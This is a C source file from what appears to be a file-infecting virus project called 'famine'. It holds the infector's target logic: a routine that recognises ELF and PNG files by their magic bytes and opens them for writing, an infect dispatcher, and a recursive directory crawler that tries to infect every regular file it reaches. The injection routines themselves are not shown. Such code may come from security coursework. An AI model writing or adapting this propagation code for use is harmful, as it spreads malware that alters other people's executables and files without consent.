
#include "includes/famine.h"
#include "includes/files/file.h"
#include "includes/crawler.h"
#include "includes/lib.h"
#include "includes/elf.h"
#include "includes/png.h"
#include "includes/logger.h"

#include <dirent.h>
#include <stdbool.h>
#include <stddef.h>
#include <stdio.h>
#include <sys/stat.h>
#include <stdlib.h>

static t_file_type	identify(FILE *stream)
{
	char		buff[8] = { 0 };

	if (!stream)
		return (FILE_UNKNOWN);
	// Read 8 bytes (contain most of header)
	if (fread(&buff, sizeof(char), 8, stream) == 0)
		return (FILE_UNKNOWN);
	// Return at the beginning of the file
	fseek(stream, 0, SEEK_SET);
	// Check if the magic number is an "\x0x7FELF" who indicate that the file is an ELF
	if (buff[0] == ELFMAG0 && buff[1] == ELFMAG1
		&& buff[2] == ELFMAG2 && buff[3] == ELFMAG3)
	{
		if (buff[4] == ELFCLASS32)
			return (FILE_ELF32);
		if (buff[4] == ELFCLASS64)
			return (FILE_ELF64);
	}
	else if (fn_strcmp(buff, PNG_MAGIC) == 0)
		return (FILE_PNG);
	return (FILE_UNKNOWN);
}

static bool	init_infect(const char *filepath, t_file *file)
{

	// Open the binary file
	file->stream = fopen(filepath, "r+");
	if (!file->stream)
	{
		writeLog(craftLog("Failed to open the file %s", filepath), LOG_ERROR);
		return (false);
	}

	// Go at the end of the file to get the total size and return at the begining
	fseek(file->stream, 0, SEEK_END);
	file->filesize = ftell(file->stream);
	fseek(file->stream, 0, SEEK_SET);

	// Identify the file type
	file->type = identify(file->stream);

	return (true);
}

void	infect(const char *filepath)
{
	t_file		file = { 0 };

	if (!init_infect(filepath, &file))
		return;
	switch (file.type) {
		case FILE_ELF32:
		case FILE_ELF64:
			file.info = calloc(1, sizeof(t_elf));
			if (!file.info)
			{
				writeLog(craftLog("Failed to allocate memory for %s t_elf struct", filepath), LOG_ERROR);
				break;
			}
			// We will need it later for the injection
			(*(t_elf *)(file.info)).filesize = &file.filesize;
			(*(t_elf *)(file.info)).bits = file.type == FILE_ELF32 ? 32u : 64u;
			file.filepath = filepath;
			infectElf(file.stream, &file);
			break;
		case FILE_PNG:
			file.info = calloc(1, sizeof(t_png));
			if (!file.info)
			{
				writeLog(craftLog("Failed to allocate memory for %s t_png struct", filepath), LOG_ERROR);
				break;
			}
			// We will need it later for the injection
			file.filepath = filepath;
			infectPNG(&file);
			break;
		default:
			break;
	}
	if (file.info)
		free(file.info);
	if (file.stream)
		fclose(file.stream);
}

static char *createNextLocation(const char *current_location, const char *to_go)
{
	char	*new_location = NULL;
	// Calculate the total size of our new string
	size_t	new_location_size = fn_strlen(current_location) + fn_strlen(to_go) + 1 + 1;

	if (!current_location || !to_go)
		return (NULL);
	// Allocate memory for the new string
	new_location = malloc(new_location_size * sizeof(char));
	if (!new_location)
		return (new_location);

	// 1 for the "/" between the current_location adn the to_go
	// 1 for the "\0" at the end
	snprintf(new_location, new_location_size, "%s/%s" , current_location, to_go);
	return (new_location);
}
/*
 * @name   getEntryType
 * @brief  Get the type of the entry
 * @return It return a t_entry_type with the corresponding type
 */
static t_entry_type	getEntryType(const char *filepath)
{
	struct stat st;

	if (lstat(filepath, &st) == -1)
		return (ENTRY_ERROR);
	if (S_ISLNK(st.st_mode))
		return (ENTRY_INVALID);
	if (S_ISREG(st.st_mode))
		return (ENTRY_REGULAR);
	if (S_ISDIR(st.st_mode))
		return (ENTRY_DIR);
	return (ENTRY_INVALID);
}

/*
 * @name   crawl
 * @brief  This function will search in every sub-directory recursively to find
 *         if there an ELF (both 32/64 bits there)
 * @return true if the function have it norrmal behiavor, false if a probleme happend
 */
void	crawl(char *current_location, size_t iteration)
{
	// "de" is the structure who represente the current entry on the directory.
	// It provided information like his name, his mode (if is file, directory,
	// symlink, ...) and many more information
	struct dirent		*de;
	// "dir_ptr" is simply a pointer to the current directory
	DIR					*dir_ptr;
	// "new_location" is a string who will contain the new location path on the
	// system. He is craft with the location we are currently on and the entry
	// we currently have
	char				*new_location = NULL;

	// Open the current directory
	dir_ptr = opendir(current_location);
	if (!dir_ptr)
	{
		writeLog(craftLog("Failed to open directory %s", current_location), LOG_ERROR);
		return;
	}

	while ((de = readdir(dir_ptr)))
	{
		// Ignore directory . and ..
		if (fn_strcmp(de->d_name, ".") == 0 || fn_strcmp(de->d_name, "..") == 0)
			continue;
		// Create the string with the new location on it /!\ memory allocation here
		new_location = createNextLocation(current_location, de->d_name);
		if (!new_location)
		{
			writeLog(craftLog("Failed to allocated memory for %s/%s", current_location, de->d_name), LOG_ERROR);
			goto epilogue;
		}

		t_entry_type	type = getEntryType(new_location);
		if (type == ENTRY_DIR)
		{
			// If the current entry is a directory, our program will be recursivelly called
			// the function himself to go on the directory and sesarch for file on it
			crawl(new_location, iteration + 1);
		}
		else if (type == ENTRY_REGULAR)
		{
			// If the entry is a regular file, our program will try to infect it if is
			// and ELF or PNG file
			infect(new_location);
		}
		if (new_location)
		{
			// Since new_location is allocated, we need to free it
			free(new_location);
			new_location = NULL;
		}
	}
	epilogue:
		closedir(dir_ptr);
		if (new_location)
		{
			free(new_location);
			new_location = NULL;
		}
	return;
}
